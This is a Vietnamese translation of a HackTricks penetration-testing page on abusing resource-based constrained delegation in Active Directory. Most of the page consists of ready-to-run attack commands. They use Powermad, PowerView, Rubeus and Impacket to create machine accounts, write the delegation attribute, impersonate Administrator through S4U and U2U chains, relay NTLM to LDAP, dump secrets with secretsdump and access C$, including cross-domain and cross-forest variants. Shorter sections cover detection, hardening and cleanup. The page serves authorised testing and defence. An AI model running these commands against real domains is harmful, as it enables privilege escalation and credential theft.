# <span class="translation-source-anchor" id="resource-based-constrained-delegation"></span>Ủy quyền bị giới hạn dựa trên tài nguyên

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basics-of-resource-based-constrained-delegation"></span>Kiến thức cơ bản về ủy quyền bị giới hạn dựa trên tài nguyên

Ủy quyền bị giới hạn dựa trên tài nguyên (RBCD) tương tự như [ủy quyền bị giới hạn](constrained-delegation.md), nhưng hướng tin cậy bị đảo ngược. Ủy quyền bị giới hạn truyền thống ghi nhận những dịch vụ mà một principal có thể ủy quyền đến; RBCD ghi nhận trên **tài nguyên đích** những principal nào có thể mạo danh người dùng trên tài nguyên đó.<sup>[[12]](#references)</sup>

Thuộc tính _**msDS-AllowedToActOnBehalfOfOtherIdentity**_ của đối tượng đích chứa bộ mô tả bảo mật xác định các principal được phép thay mặt những danh tính khác hoạt động trên tài nguyên đó.

Một khác biệt quan trọng nữa là principal có đủ **quyền ghi đối với tài khoản máy tính** (`GenericAll`, `GenericWrite`, `WriteDacl`, `WriteProperty` và các quyền tương tự) có thể đặt _**msDS-AllowedToActOnBehalfOfOtherIdentity**_. Việc cấu hình ủy quyền bị giới hạn truyền thống thường đòi hỏi quyền truy cập quản trị đặc quyền cao hơn.<sup>[[1]](#references)</sup>

Cụ thể hơn, việc thay đổi các thiết lập ủy quyền bị giới hạn kiểu cổ điển thường bị chi phối bởi quyền `SeEnableDelegationPrivilege` trên bộ điều khiển miền; quyền này thường chỉ do các quản trị viên có đặc quyền cao nắm giữ. RBCD chuyển quyền quyết định sang bộ mô tả bảo mật của đối tượng đích, vì vậy quyền ghi vào thuộc tính thích hợp của đối tượng máy tính có thể là đủ mà không cần quyền người dùng đó.<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="new-concepts"></span>Khái niệm mới

Cờ **`TrustedToAuthForDelegation`** trong `userAccountControl` thường được mô tả là điều kiện tiên quyết cho **S4U2Self**, nhưng điều đó chưa đầy đủ.\
Một principal dịch vụ có SPN có thể yêu cầu S4U2Self mà không cần cờ này. Khi có `TrustedToAuthForDelegation`, vé dịch vụ được trả về có thể **chuyển tiếp**; nếu không có, vé thường **không thể chuyển tiếp**.<sup>[[5]](#references)</sup>

Ủy quyền bị giới hạn truyền thống từ chối **TGS không thể chuyển tiếp** ở bước S4U2Proxy. RBCD có thể chấp nhận vé S4U2Self đó khi bộ mô tả bảo mật của đích cho phép dịch vụ yêu cầu.<sup>[[1]](#references)[[2]](#references)[[16]](#references)</sup>

### <span class="translation-source-anchor" id="attack-structure"></span>Cấu trúc tấn công

> Nếu bạn có **đặc quyền tương đương quyền ghi** đối với một **tài khoản máy tính**, bạn có thể giành được quyền truy cập đặc quyền vào máy đó.

Giả sử kẻ tấn công đã có **đặc quyền tương đương quyền ghi đối với đối tượng máy tính của nạn nhân**.

1. Kẻ tấn công **xâm phạm** một tài khoản có **SPN** hoặc **tạo một tài khoản** ("Dịch vụ A"). Theo mặc định, người dùng miền đã xác thực có thể tạo tối đa 10 đối tượng máy tính, theo thiết lập **_MachineAccountQuota_**; một đối tượng máy tính tự động cung cấp các SPN có thể sử dụng.
2. Kẻ tấn công **lạm dụng quyền WRITE** trên máy tính của nạn nhân (Dịch vụ B) để cấu hình **ủy quyền bị giới hạn dựa trên tài nguyên, cho phép Dịch vụ A mạo danh bất kỳ người dùng nào** đối với máy tính nạn nhân đó (Dịch vụ B).
3. Kẻ tấn công dùng Rubeus để thực hiện **toàn bộ cuộc tấn công S4U** (S4U2Self và S4U2Proxy) từ Dịch vụ A sang Dịch vụ B, thay mặt một người dùng **có quyền truy cập đặc quyền vào Dịch vụ B**.
   1. S4U2Self (từ tài khoản SPN bị xâm phạm hoặc mới tạo): yêu cầu **TGS đại diện cho Administrator tới Dịch vụ A** (không thể chuyển tiếp).
   2. S4U2Proxy: dùng **TGS không thể chuyển tiếp** đó để yêu cầu vé dịch vụ đại diện cho **Administrator** tới **máy chủ của nạn nhân**.
   3. Vé không thể chuyển tiếp vẫn có thể hoạt động trong luồng RBCD này vì Dịch vụ A được cho phép trong bộ mô tả bảo mật của tài nguyên đích.
4. Kẻ tấn công có thể **pass-the-ticket** và **mạo danh** người dùng để giành **quyền truy cập vào ServiceB của nạn nhân**.<sup>[[1]](#references)</sup>

`MachineAccountQuota=0` chặn con đường tạo máy tính mặc định, nhưng không loại bỏ quyền ghi trên đối tượng máy tính mục tiêu hoặc quyền kiểm soát một tài khoản hiện có. Đôi khi có thể dùng một người dùng thông thường bị kiểm soát, không có SPN, làm principal ủy quyền thông qua [phương thức U2U không cần SPN](#spn-less-cross-domain--cross-forest-rbcd), kể cả trong cùng một miền. Con đường đó vẫn cần quyền ghi RBCD có hiệu lực, quyền kiểm soát thông tin xác thực của người dùng ủy quyền, một danh tính bị mạo danh có thể được ủy quyền, hành vi mã hóa Kerberos tương thích và việc thay đổi NT hash gây gián đoạn tài khoản. Hãy xem đây là các điều kiện tiên quyết riêng biệt; chỉ riêng thuộc tính RBCD trống hoặc quota bằng 0 không chứng minh được rằng việc này thành công hay an toàn.

Bộ mô tả RBCD hiện có cũng có thể chỉ định một **nhóm** thay vì trực tiếp chỉ định máy tính ủy quyền. Nếu bạn kiểm soát một tài khoản máy tính có SPN và có thể thêm tài khoản đó vào nhóm, tư cách thành viên mới có thể tạo ra đường dẫn ủy quyền mà không cần thay đổi thuộc tính RBCD của máy tính mục tiêu. Trước khi kết luận đường dẫn này hoạt động, hãy kiểm tra ACL ghi tư cách thành viên có hiệu lực của nhóm (bao gồm các ACE từ chối), tư cách thành viên lồng nhau và việc làm mới token, SID của principal được chỉ định trong bộ mô tả, các hạn chế ủy quyền của tài khoản bị mạo danh và SPN dịch vụ mục tiêu.

Để kiểm tra _**MachineAccountQuota**_ của miền, bạn có thể dùng:

```bash
Get-DomainObject -Identity "dc=domain,dc=local" -Domain domain.local | select MachineAccountQuota
```

## <span class="translation-source-anchor" id="attack"></span>Tấn công

### <span class="translation-source-anchor" id="creating-a-computer-object"></span>Tạo đối tượng máy tính

Bạn có thể tạo đối tượng máy tính trong miền bằng **[powermad](https://github.com/Kevin-Robertson/Powermad):**<sup>[[3]](#references)[[4]](#references)</sup>

```bash
import-module powermad
New-MachineAccount -MachineAccount SERVICEA -Password $(ConvertTo-SecureString '123456' -AsPlainText -Force) -Verbose

# Check if created
Get-DomainComputer SERVICEA
```

### <span class="translation-source-anchor" id="configuring-resource-based-constrained-delegation"></span>Cấu hình ủy quyền bị giới hạn dựa trên tài nguyên

**Sử dụng mô-đun PowerShell Active Directory**<sup>[[4]](#references)</sup>

```bash
Set-ADComputer $targetComputer -PrincipalsAllowedToDelegateToAccount SERVICEA$ #Assign delegation privileges
Get-ADComputer $targetComputer -Properties PrincipalsAllowedToDelegateToAccount #Check that it worked
```

**Sử dụng powerview**<sup>[[3]](#references)</sup>

```bash
$ComputerSid = Get-DomainComputer FAKECOMPUTER -Properties objectsid | Select -Expand objectsid
$SD = New-Object Security.AccessControl.RawSecurityDescriptor -ArgumentList "O:BAD:(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;$ComputerSid)"
$SDBytes = New-Object byte[] ($SD.BinaryLength)
$SD.GetBinaryForm($SDBytes, 0)
Get-DomainComputer $targetComputer | Set-DomainObject -Set @{'msds-allowedtoactonbehalfofotheridentity'=$SDBytes}

#Check that it worked
Get-DomainComputer $targetComputer -Properties 'msds-allowedtoactonbehalfofotheridentity'

msds-allowedtoactonbehalfofotheridentity
----------------------------------------
{1, 0, 4, 128...}
```

### <span class="translation-source-anchor" id="performing-a-complete-s4u-attack-windowsrubeus"></span>Thực hiện đầy đủ cuộc tấn công S4U (Windows/Rubeus)

Trước tiên, chúng ta đã tạo đối tượng Máy tính mới bằng mật khẩu `123456`, vì vậy cần hash của mật khẩu đó:<sup>[[3]](#references)[[4]](#references)</sup>

```bash
.\Rubeus.exe hash /password:123456 /user:FAKECOMPUTER$ /domain:domain.local
```

Lệnh này sẽ in ra các hash RC4 và AES cho tài khoản đó.\
Bây giờ có thể thực hiện cuộc tấn công:<sup>[[3]](#references)[[4]](#references)</sup>

```bash
rubeus.exe s4u /user:FAKECOMPUTER$ /aes256:<aes256 hash> /aes128:<aes128 hash> /rc4:<rc4 hash> /impersonateuser:administrator /msdsspn:cifs/victim.domain.local /domain:domain.local /ptt
```

Bạn có thể tạo thêm vé cho nhiều dịch vụ hơn chỉ với một lần yêu cầu bằng tham số `/altservice` của Rubeus:

```bash
rubeus.exe s4u /user:FAKECOMPUTER$ /aes256:<AES 256 hash> /impersonateuser:administrator /msdsspn:cifs/victim.domain.local /altservice:krbtgt,cifs,host,http,winrm,RPCSS,wsman,ldap /domain:domain.local /ptt
```

> [!CAUTION]
> Người dùng có thể được đánh dấu là **"Tài khoản nhạy cảm và không thể ủy quyền."** Nếu bật cờ này, tài khoản không thể bị mạo danh thông qua quy trình ủy quyền này. BloodHound hiển thị thuộc tính này trong quá trình phân tích.

### <span class="translation-source-anchor" id="linux-tooling-end-to-end-rbcd-with-impacket-2024"></span>Công cụ Linux: RBCD toàn trình với Impacket (2024 trở đi)

Nếu thao tác trên Linux, bạn có thể thực hiện toàn bộ chuỗi RBCD bằng các công cụ Impacket chính thức:<sup>[[6]](#references)[[7]](#references)</sup>

```bash
# 1) Create attacker-controlled machine account (respects MachineAccountQuota)
impacket-addcomputer -computer-name 'FAKE01$' -computer-pass 'P@ss123' -dc-ip 192.168.56.10 'domain.local/jdoe:Summer2025!'

# 2) Grant RBCD on the target computer to FAKE01$
#    -action write appends/sets the security descriptor for msDS-AllowedToActOnBehalfOfOtherIdentity
impacket-rbcd -delegate-to 'VICTIM$' -delegate-from 'FAKE01$' -dc-ip 192.168.56.10 -action write 'domain.local/jdoe:Summer2025!'

# 3) Request an impersonation ticket (S4U2Self+S4U2Proxy) for a privileged user against the victim service
impacket-getST -spn cifs/victim.domain.local -impersonate Administrator -dc-ip 192.168.56.10 'domain.local/FAKE01$:P@ss123'

# 4) Use the ticket (ccache) against the target service
export KRB5CCNAME=$(pwd)/Administrator.ccache
# Example: dump local secrets via Kerberos (no NTLM)
impacket-secretsdump -k -no-pass Administrator@victim.domain.local
```

Ghi chú
- Nếu bắt buộc ký LDAP/LDAPS, hãy dùng `impacket-rbcd -use-ldaps ...`.
- Ưu tiên khóa AES; nhiều miền hiện đại hạn chế RC4. Cả Impacket và Rubeus đều hỗ trợ quy trình chỉ dùng AES.
- Impacket có thể viết lại `sname` ("AnySPN") cho một số công cụ, nhưng hãy lấy SPN chính xác bất cứ khi nào có thể (ví dụ: CIFS/LDAP/HTTP/HOST/MSSQLSvc).

### <span class="translation-source-anchor" id="reflective-rbcd-for-an-spn-less-kerberos-only-delegator"></span>RBCD phản chiếu cho bên ủy quyền Kerberos-only không có SPN

Người dùng bị xâm nhập có **`msDS-AllowedToDelegateTo` nhưng không có SPN hoặc `TrustedToAuthForDelegation`** không thể tạo vé bằng chứng có thể chuyển tiếp cần thiết cho [ủy quyền bị giới hạn chỉ dùng Kerberos](constrained-delegation.md#protocol-transition-vs-kerberos-only-constrained-delegation) với S4U2Self thông thường.<sup>[[1]](#references)[[18]](#references)</sup> Nếu người dùng đó có thể ghi RBCD trên đối tượng AD **của chính mình** , một tài khoản có SPN do kẻ tấn công kiểm soát có thể ủy quyền *cho người dùng đó* trước tiên.<sup>[[1]](#references)[[18]](#references)</sup> Bước chuyển RBCD này tạo ra một vé có thể chuyển tiếp cho người dùng bị mạo danh đến tài khoản không có SPN, vé này trở thành bằng chứng cho S4U2Proxy thứ hai đến một SPN trong danh sách cho phép ủy quyền cổ điển của tài khoản bị xâm nhập.<sup>[[18]](#references)[[19]](#references)</sup>

Đối với bước đầu tiên không có SPN, yêu cầu S4U2Proxy của tài khoản trợ giúp phải dùng **U2U**: `enc-tkt-in-skey` khiến KDC mã hóa vé bằng khóa phiên TGT của bên ủy quyền thay vì tra cứu khóa SPN.<sup>[[18]](#references)[[19]](#references)</sup> KDC cũng cần bit RBCD trong `PA-PAC-OPTIONS`, TGT của bên ủy quyền và vé bằng chứng S4U2Self.<sup>[[18]](#references)[[20]](#references)</sup> Bản fork `getST.py` Impacket của tác giả bổ sung `-nospn` và `-tgt` cho yêu cầu này; hỗ trợ `-nospn`/`-tgt` nằm trong PR #2324 của Impacket chính thức, vì vậy hãy dùng bản fork được liên kết thay vì cho rằng `getST.py` tiêu chuẩn hỗ trợ bước đó.<sup>[[18]](#references)[[20]](#references)</sup>

Ví dụ này giả định `svc_web` đã bị xâm nhập, có thể ghi thuộc tính RBCD của chính nó và được phép ủy quyền đến `host/dc01.corp.local`. Ví dụ cũng giả định có thể tạo một tài khoản trợ giúp có SPN, RC4 được cho phép và `Administrator` được chọn có thể được ủy quyền. Yêu cầu một **TGT RC4** bằng hàm băm NT của tài khoản bị xâm nhập. Chạy **đầu tiên** `getST.py` từ bản fork của tác giả; kiểm tra đầu ra của `describeTicket.py` và thay bằng **khóa phiên TGT RC4** của nó bên dưới. Lệnh `getST.py` cuối cùng có thể dùng Impacket tiêu chuẩn. Thực hiện yêu cầu TGT **trước khi** đổi hàm băm NT; thay đổi này làm gián đoạn tài khoản dịch vụ cho đến khi đặt lại mật khẩu.<sup>[[17]](#references)[[18]](#references)[[19]](#references)[[20]](#references)</sup>

```bash
pypykatz crypto nt 'OldPass!'
getTGT.py -hashes ':<CURRENT_NT_HASH>' 'corp.local/svc_web' -dc-ip 10.0.0.10
describeTicket.py svc_web.ccache
addcomputer.py -computer-name 'HELPER$' -computer-pass 'HelperPass!' -dc-ip 10.0.0.10 'corp.local/svc_web:OldPass!'
rbcd.py -delegate-from 'HELPER$' -delegate-to svc_web -action write -dc-ip 10.0.0.10 'corp.local/svc_web:OldPass!'
changepasswd.py 'corp.local/svc_web:OldPass!@10.0.0.10' -newhashes ':<RC4_TGT_SESSION_KEY>'
python3 ./getST.py -u2u -impersonate Administrator -nospn svc_web -tgt svc_web.ccache -dc-ip 10.0.0.10 'corp.local/HELPER$:HelperPass!'
KRB5CCNAME=svc_web.ccache impacket-getST -impersonate Administrator -spn host/dc01.corp.local -additional-ticket 'Administrator@svc_web@CORP.LOCAL.ccache' -k -no-pass -dc-ip 10.0.0.10 'corp.local/svc_web'
```

Khác với [lộ trình RBCD không có SPN bên dưới](#spn-less-cross-domain--cross-forest-rbcd), chuỗi này dùng tài khoản không có SPN làm **đích RBCD, sau đó là bên ủy quyền KCD cổ điển**. Lộ trình này vẫn cần một tài khoản khác có SPN mà bạn kiểm soát. Nếu `MachineAccountQuota=0`, tài khoản SPN đã bị kiểm soát có thể thay thế máy tính mới; chỉ riêng hạn mức bằng không không ngăn được lộ trình này.<sup>[[18]](#references)[[19]](#references)</sup>

## <span class="translation-source-anchor" id="cross-domain--cross-forest-rbcd"></span>RBCD xuyên miền và xuyên rừng

Nếu **principal ủy quyền** mà bạn kiểm soát nằm trong **miền khác** (hoặc thậm chí **rừng khác**) với **máy tính tài nguyên**, hành vi lạm dụng vẫn là **RBCD**, nhưng luồng vé không còn là `S4U2Self -> S4U2Proxy` thường dùng trong một miền.

### <span class="translation-source-anchor" id="cross-domain-rbcd-configure-the-foreign-principal-by-sid"></span>RBCD xuyên miền: cấu hình principal bên ngoài bằng SID

Khi đặt `msDS-AllowedToActOnBehalfOfOtherIdentity` từ **miền khác**, máy/người dùng bên ngoài có thể **không phân giải được bằng tên** trong LDAP của miền đích. Trong trường hợp đó, hãy cấu hình mục ủy quyền bằng **SID** của principal bên ngoài thay vì sAMAccountName/UPN.

Điều này đặc biệt đáng lưu ý khi chuyển tiếp NTLM đến LDAP bằng `ntlmrelayx.py`:<sup>[[9]](#references)</sup>

```bash
sudo ntlmrelayx.py -smb2support -t ldap://192.168.90.217 \
  --no-dump --no-da --no-validate-privs \
  --delegate-access \
  --escalate-user S-1-5-21-3104832133-133926542-3798009529-1106 \
  --sid
```

Notes:
- `--sid` cho `ntlmrelayx.py` biết cần coi `--escalate-user` là SID, điều này cần thiết khi tài khoản ủy quyền thuộc miền khác với miền đích.
- Ngay cả khi công cụ in ra `User not found in LDAP`, thao tác ghi thông tin ủy quyền vẫn có thể thành công vì bộ mô tả bảo mật lưu trực tiếp SID ngoại miền.

### <span class="translation-source-anchor" id="cross-domain-rbcd-cross-realm-s4u-sequence"></span>RBCD liên miền: chuỗi S4U xuyên vùng Kerberos

Sau khi principal ngoại miền được thêm vào `msDS-AllowedToActOnBehalfOfOtherIdentity`, quy trình liên miền hoạt động như sau:<sup>[[9]](#references)[[13]](#references)</sup>

1. Lấy một **TGT** cho principal ủy quyền từ miền của chính principal đó.
2. Yêu cầu một **TGT chuyển tiếp** cho `krbtgt/<target-domain>`.
3. Yêu cầu một **chuyển tiếp S4U2Self xuyên vùng Kerberos** cho người dùng bị mạo danh trên DC của miền đích.
4. Yêu cầu vé **S4U2Self** thực sự cho người dùng đó, quay lại miền của bên ủy quyền.
5. Thực hiện **S4U2Proxy** trong miền của bên ủy quyền để lấy vé chuyển tiếp cho miền đích.
6. Thực hiện **S4U2Proxy** cuối cùng trên DC của miền đích để lấy vé dịch vụ cho `cifs/host.target`, `host/host.target`, v.v.

Đây là lý do các công cụ Linux tiêu chuẩn thường thất bại với RBCD liên miền:<sup>[[9]](#references)</sup>
- **realm** trong yêu cầu có thể cần khác với realm của TGT được dùng trong `TGS-REQ`
- chuỗi này cần các **bước S4U2Proxy độc lập**, chứ không chỉ có `S4U2Self` hoặc `S4U2Self` ngay sau đó là một `S4U2Proxy` duy nhất

### <span class="translation-source-anchor" id="cross-domain-rbcd-from-linux"></span>RBCD liên miền từ Linux

Synacktiv đã công bố một bản triển khai `getST.py` của Impacket, cho phép tái hiện chuỗi xuyên vùng Kerberos trên Linux bằng cách xử lý tường minh hai KDC:<sup>[[9]](#references)[[11]](#references)</sup>

```bash
python3 ./getST.py dev.asgard.local/rbcd_test\$:R[...]5 -k \
  -dc-ip 192.168.90.131 \
  -targetdc 192.168.90.217 \
  -targetdomain asgard.local \
  -impersonate thor_adm \
  -spn cifs/workstation.asgard.local

KRB5CCNAME=thor_adm@cifs_workstation.asgard.local@ASGARD.LOCAL.ccache \
  ./smbclient.py "asgard.local/thor_adm@workstation.asgard.local" \
  -k -no-pass -dc-ip 192.168.90.217
```

Về mặt vận hành, các tham số mới là:
- `-dc-ip`: DC của miền **ủy quyền**
- `-targetdomain`: miền của **máy tính tài nguyên**
- `-targetdc`: DC của miền **tài nguyên**

### <span class="translation-source-anchor" id="cross-forest-rbcd-limitations"></span>Giới hạn của RBCD xuyên rừng

RBCD xuyên rừng có một giới hạn quan trọng: **người dùng bị mạo danh phải thuộc cùng rừng với principal ủy quyền**. Nói cách khác, nếu tài khoản máy tính do bạn kiểm soát nằm trong `valhalla.local` còn tài nguyên đích nằm trong `asgard.local`, thì nhìn chung bạn **không thể** mạo danh tùy ý người dùng `asgard.local` để truy cập tài nguyên đó thông qua RBCD.<sup>[[9]](#references)</sup>

Tuy vậy, vẫn có thể khai thác trong các trường hợp:
- người dùng trong **rừng ủy quyền** là **quản trị viên cục bộ** (hoặc có đặc quyền tương đương) trên máy chủ lưu trữ tài nguyên ở rừng kia
- một trust cho phép đường dẫn xác thực bắt buộc và SID bên ngoài được chấp nhận trong bộ mô tả bảo mật của máy tính đích

### <span class="translation-source-anchor" id="cross-forest-rbcd-protocol-quirks"></span>Các điểm khác thường của giao thức RBCD xuyên forest

RBCD xuyên forest không chỉ là “xuyên miền cộng thêm một trust”. Luồng quan sát được bao gồm hai điểm khác thường mà các công cụ phổ biến trước đây thường bỏ sót:<sup>[[9]](#references)</sup>

1. Một yêu cầu **S4U2Proxy** bổ sung, đặt **`PA-PAC-OPTIONS=branch-aware`**
2. Vé dịch vụ cuối cùng có thể được trả về bằng **RC4** ngay cả khi đã yêu cầu các etype khác

Luồng thực tế như sau:

1. Lấy TGT cho principal ủy quyền trong forest A.
2. Yêu cầu **S4U2Self** cho người dùng bị mạo danh trong forest A.
3. Yêu cầu **S4U2Proxy** trong forest A để lấy TGT giới thiệu cho forest B.
4. Gửi yêu cầu **S4U2Proxy** thứ hai trong forest A **mà không** đính kèm vé S4U2Self làm vé bổ sung, nhưng bật `branch-aware`, để lấy một TGT giới thiệu khác cho forest B.
5. Tùy chọn, yêu cầu một vé dịch vụ thông thường trong forest B cho principal ủy quyền (không cần vé này để thực hiện hành vi khai thác cuối cùng).
6. Dùng các vé giới thiệu từ bước 3 và 4 để yêu cầu vé **S4U2Proxy** cuối cùng trong forest B, cho người dùng forest A bị mạo danh, tới SPN đích.

### <span class="translation-source-anchor" id="cross-forest-rbcd-from-linux"></span>RBCD xuyên forest từ Linux

Nhánh Impacket tương ứng của Synacktiv bổ sung tùy chọn `-forest` cho logic này:<sup>[[9]](#references)[[11]](#references)</sup>

```bash
python3 ./getST.py -spn 'cifs/workstation.asgard.local' \
  -impersonate 'v_thor' \
  -dc-ip VALHALLA.local \
  valhalla.local/'desktop$' \
  -targetdc ASGARD.local \
  -targetdomain asgard.local \
  -aesKey 4[...]f \
  -forest
```

### <span class="translation-source-anchor" id="recursive-multi-domain-rbcd-3-domains"></span>RBCD đệ quy nhiều miền (từ 3 miền trở lên)

Trong **các forest nhiều miền**, cả **S4U2Self** lẫn **S4U2Proxy** đều có thể chạy **đệ quy** thay vì dừng lại sau một lần giới thiệu:

- **S4U2Self đệ quy**: yêu cầu `S4U2Self` đầu tiên được gửi tới **miền của người dùng bị mạo danh**, các chặng trung gian giữa miền cha/con được đi qua bằng các lượt giới thiệu `TGS-REQ` thông thường cho `krbtgt/<REALM>`, và **`S4U2Self` cuối cùng** được gửi trong **miền riêng của principal ủy quyền**.
- Điều này có nghĩa là **chỉ cần nắm giữ một TGT** cho tài khoản máy cũng có thể đủ để mạo danh **quản trị viên từ một miền khác trong cùng forest** và yêu cầu `cifs/host`, `host/host`, `wsman/host`, v.v.
- **S4U2Proxy đệ quy** đi theo chuỗi trust theo cách tương tự: các chặng trung gian dùng lại vé trước đó làm TGT trong khi yêu cầu lượt giới thiệu `krbtgt/<REALM>` tiếp theo, và chỉ chặng cuối cùng mới trả về vé dịch vụ cuối cùng.<sup>[[10]](#references)</sup>

Ví dụ thực tế trong cùng forest:

```bash
KRB5CCNAME=MIN-FRPERSO-01\$.ccache getST.py 'minus.sub.frperso.local/MIN-FRPERSO-01$' -k -no-pass \
  -impersonate Administrator@frperso.local -self \
  -altservice cifs/min-frperso-01.minus.sub.frperso.local

KRB5CCNAME=Administrator@frperso.local@cifs_min-frperso-01.minus.sub.frperso.local@MINUS.SUB.FRPERSO.LOCAL.ccache \
  smbclient.py frperso.local/Administrator@min-frperso-01.minus.sub.frperso.local -k -no-pass
```

### <span class="translation-source-anchor" id="spn-less-cross-domain--cross-forest-rbcd"></span>RBCD xuyên miền/xuyên forest không cần SPN

Nếu **principal ủy quyền là người dùng không có SPN**, lượt `S4U2Self` đệ quy cuối cùng sẽ thất bại với **`KDC_ERR_S_PRINCIPAL_UNKNOWN`**. Cách khắc phục là **chỉ thử lại chặng cuối bằng `S4U2Self+U2U`**.<sup>[[10]](#references)</sup>

Tóm tắt chuỗi khai thác:

1. Xác thực bằng **mã băm NT** để buộc KDC ưu tiên **RC4-HMAC (etype 23)**.
2. Trước tiên, yêu cầu **`-self -u2u`** và giữ vé đó riêng biệt với bước proxy sau này.
3. Trích xuất **khóa phiên TGT** bằng `describeTicket.py`.
4. Thay **mã băm NT** của người dùng bằng **khóa phiên** đó bằng `changepasswd.py -newhashes <session_key>`.
5. Dùng lại vé `S4U2Self+U2U` làm **`-additional-ticket`** trong một yêu cầu **`-proxy`** riêng.

```bash
getST.py sub.frperso.local/Administrator -hashes ':<nthash>' \
  -impersonate Administrator@frperso.local -self -u2u
describeTicket.py Administrator.ccache
changepasswd.py sub.frperso.local/Administrator@sub-frperso-01.sub.frperso.local \
  -hashes ':<nthash>' -newhashes <tgt_session_key>
KRB5CCNAME=Administrator.ccache getST.py sub.frperso.local/Administrator -k -no-pass \
  -impersonate Administrator@frperso.local -proxy -proxydomain frpublic.local \
  -spn cifs/frpublic-01.frpublic.local -additional-ticket '<u2u_ticket.ccache>'
```

Các lưu ý khi vận hành:

- Khi **chặng tin cậy đầu tiên đã thuộc một forest khác**, hãy ưu tiên thuật toán **có xét đến nhánh** (`getST.py ... -forest`) để khớp với hành vi gốc của Windows. Nếu forest bên ngoài chỉ được tiếp cận ở **chặng sau** trong chuỗi, luồng đệ quy không xét đến nhánh vẫn có thể hoạt động.<sup>[[9]](#references)</sup>
- Trên các bộ điều khiển miền **Windows Server 2022/2025** gần đây, việc ép dùng RC4 có thể thất bại với **`KDC_ERR_ETYPE_NOSUPP`** do RC4 bị loại bỏ; điều này có thể khiến **RBCD không có SPN trở nên bất khả thi** , dù RBCD cổ điển dựa trên SPN vẫn hoạt động với AES.<sup>[[15]](#references)</sup>
- Chạy **`S4U2Self+U2U` trước khi thay đổi mã băm/mật khẩu của người dùng**: `SamrChangePasswordUser` **không** tính lại các khóa AES Kerberos của tài khoản, vì vậy đổi mật khẩu trước có thể làm hỏng các yêu cầu vé sau đó.<sup>[[14]](#references)</sup>
- Tài khoản bị mạo danh vẫn phải **cho phép ủy quyền**: **Protected Users** và các tài khoản có **`NOT_DELEGATED`** / **"Tài khoản nhạy cảm và không thể được ủy quyền"** sẽ chặn chuỗi này.

## <span class="translation-source-anchor" id="detection--hardening-notes"></span>Ghi chú về phát hiện / tăng cường bảo mật

- Các đường dẫn RBCD xuyên miền/forest thường vẫn được tạo thông qua **lạm dụng ACL** hoặc **chuyển tiếp đến LDAP**. Bật **ký LDAP** và **ràng buộc kênh LDAP** trên các bộ điều khiển miền để ngăn chặn những cách thiết lập phổ biến.
- Kiểm tra ai có thể ghi vào `msDS-AllowedToActOnBehalfOfOtherIdentity` trên các đối tượng máy tính và phân giải các SID được lưu trữ, bao gồm cả **principal bảo mật bên ngoài**.
- Trong các môi trường có nhiều quan hệ tin cậy, hãy xem xét **Xác thực có chọn lọc**, **lọc SID** và liệu người dùng từ forest bên ngoài có quyền **quản trị viên cục bộ** trên máy chủ tài nguyên hay không.

### <span class="translation-source-anchor" id="accessing"></span>Truy cập

Dòng lệnh cuối cùng sẽ thực hiện **toàn bộ cuộc tấn công S4U và đưa TGS** từ Administrator vào **bộ nhớ** của máy chủ nạn nhân.\
Trong ví dụ này, một TGS cho dịch vụ **CIFS** đã được yêu cầu từ Administrator, vì vậy bạn sẽ có thể truy cập **C$**:

```bash
ls \\victim.domain.local\C$
```

### <span class="translation-source-anchor" id="abuse-different-service-tickets"></span>Lạm dụng các vé dịch vụ khác nhau

Tìm hiểu về [**các vé dịch vụ hiện có tại đây**](silver-ticket.md#available-services).

## <span class="translation-source-anchor" id="enumerating-auditing-and-cleanup"></span>Liệt kê, kiểm tra và dọn dẹp

### <span class="translation-source-anchor" id="enumerate-computers-with-rbcd-configured"></span>Liệt kê các máy tính được cấu hình RBCD

PowerShell (giải mã SD để phân giải SID):

```powershell
# List all computers with msDS-AllowedToActOnBehalfOfOtherIdentity set and resolve principals
Import-Module ActiveDirectory
Get-ADComputer -Filter * -Properties msDS-AllowedToActOnBehalfOfOtherIdentity |
  Where-Object { $_."msDS-AllowedToActOnBehalfOfOtherIdentity" } |
  ForEach-Object {
    $raw = $_."msDS-AllowedToActOnBehalfOfOtherIdentity"
    $sd  = New-Object Security.AccessControl.RawSecurityDescriptor -ArgumentList $raw, 0
    $sd.DiscretionaryAcl | ForEach-Object {
      $sid  = $_.SecurityIdentifier
      try { $name = $sid.Translate([System.Security.Principal.NTAccount]) } catch { $name = $sid.Value }
      [PSCustomObject]@{ Computer=$_.ObjectDN; Principal=$name; SID=$sid.Value; Rights=$_.AccessMask }
    }
  }
```

Impacket (đọc hoặc xóa bằng một lệnh):

```bash
# Read who can delegate to VICTIM
impacket-rbcd -delegate-to 'VICTIM$' -action read 'domain.local/jdoe:Summer2025!'
```

### <span class="translation-source-anchor" id="cleanup--reset-rbcd"></span>Dọn dẹp / đặt lại RBCD

- PowerShell (xóa thuộc tính):

```powershell
Set-ADComputer $targetComputer -Clear 'msDS-AllowedToActOnBehalfOfOtherIdentity'
# Or using the friendly property
Set-ADComputer $targetComputer -PrincipalsAllowedToDelegateToAccount $null
```

- Impacket:

```bash
# Remove a specific principal from the SD
impacket-rbcd -delegate-to 'VICTIM$' -delegate-from 'FAKE01$' -action remove 'domain.local/jdoe:Summer2025!'
# Or flush the whole list
impacket-rbcd -delegate-to 'VICTIM$' -action flush 'domain.local/jdoe:Summer2025!'
```

## <span class="translation-source-anchor" id="kerberos-errors"></span>Lỗi Kerberos

- **`KDC_ERR_ETYPE_NOTSUPP`**: Điều này có nghĩa là Kerberos được cấu hình không sử dụng DES hoặc RC4, còn bạn chỉ cung cấp hàm băm RC4. Cung cấp cho Rubeus ít nhất hàm băm AES256 (hoặc cung cấp cả các hàm băm RC4, AES128 và AES256). Ví dụ: `[Rubeus.Program]::MainString("s4u /user:FAKECOMPUTER /aes256:CC648CF0F809EE1AA25C52E963AC0487E87AC32B1F71ACC5304C73BF566268DA /aes128:5FC3D06ED6E8EA2C9BB9CC301EA37AD4 /rc4:EF266C6B963C0BB683941032008AD47F /impersonateuser:Administrator /msdsspn:CIFS/M3DC.M3C.LOCAL /ptt".split())`
- **`KDC_ERR_S_PRINCIPAL_UNKNOWN`** trong khi dùng `-self` cho người dùng thông thường: principal ủy quyền có thể **không có SPN**. Thử lại **bước nhảy cuối cùng** bằng **`S4U2Self+U2U`** thay vì `S4U2Self` thông thường.<sup>[[10]](#references)</sup>
